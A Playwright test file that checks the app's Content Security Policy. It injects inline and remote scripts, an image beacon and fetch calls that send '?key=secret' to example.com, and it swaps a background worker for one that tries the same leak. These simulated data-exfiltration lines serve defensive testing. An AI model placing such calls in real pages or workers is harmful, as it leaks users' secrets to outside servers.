import { readdir } from 'node:fs/promises'
import { test, expect } from '@playwright/test'

for (const path of ['./', './listening.html', './feedback.html'])
  test(`${path} runs no foreign code and sends nothing to unknown servers`, async ({ page }) => {
    const reached: string[] = []
    await page.route('https://example.com/**', (route) => {
      reached.push(route.request().url())
      return route.fulfill({ body: 'self.leaked = true', contentType: 'text/javascript' })
    })
    await page.goto(path)
    const result = await page.evaluate(async () => {
      const blocked: string[] = []
      document.addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective))
      const inline = document.createElement('script')
      inline.textContent = 'self.leaked = true'
      const remote = document.createElement('script')
      remote.src = 'https://example.com/x.js'
      const image = document.createElement('img')
      image.src = 'https://example.com/?key=secret'
      document.body.append(inline, remote, image)
      const sent = await fetch('https://example.com/?key=secret').then(
        () => true,
        () => false,
      )
      await new Promise((resolve) => setTimeout(resolve, 300))
      return { sent, leaked: 'leaked' in self, blocked: [...new Set(blocked)].sort() }
    })
    expect(result).toEqual({
      sent: false,
      leaked: false,
      blocked: ['connect-src', 'img-src', 'script-src-elem'],
    })
    expect(reached).toEqual([])
  })

test('background tasks are held to the same rules', async ({ page }) => {
  const script = (await readdir('dist/assets')).find((name) => /^localAsr\.worker-.*\.js$/.test(name))!
  let reached = false
  await page.route('https://example.com/**', (route) => {
    reached = true
    return route.fulfill({ body: '', headers: { 'access-control-allow-origin': '*' } })
  })
  // Keep the server's headers and put a careless library in place of the script.
  await page.route('**/' + script, async (route) =>
    route.fulfill({
      response: await route.fetch(),
      body: "fetch('https://example.com/?key=secret').then(() => postMessage(true), () => postMessage(false))",
    }),
  )
  await page.goto('./')
  const sent = await page.evaluate(
    (url) =>
      new Promise((resolve) => {
        new Worker(new URL(url, location.href), { type: 'module' }).onmessage = (e) => resolve(e.data)
      }),
    'assets/' + script,
  )
  expect(sent).toBe(false)
  expect(reached).toBe(false)
})
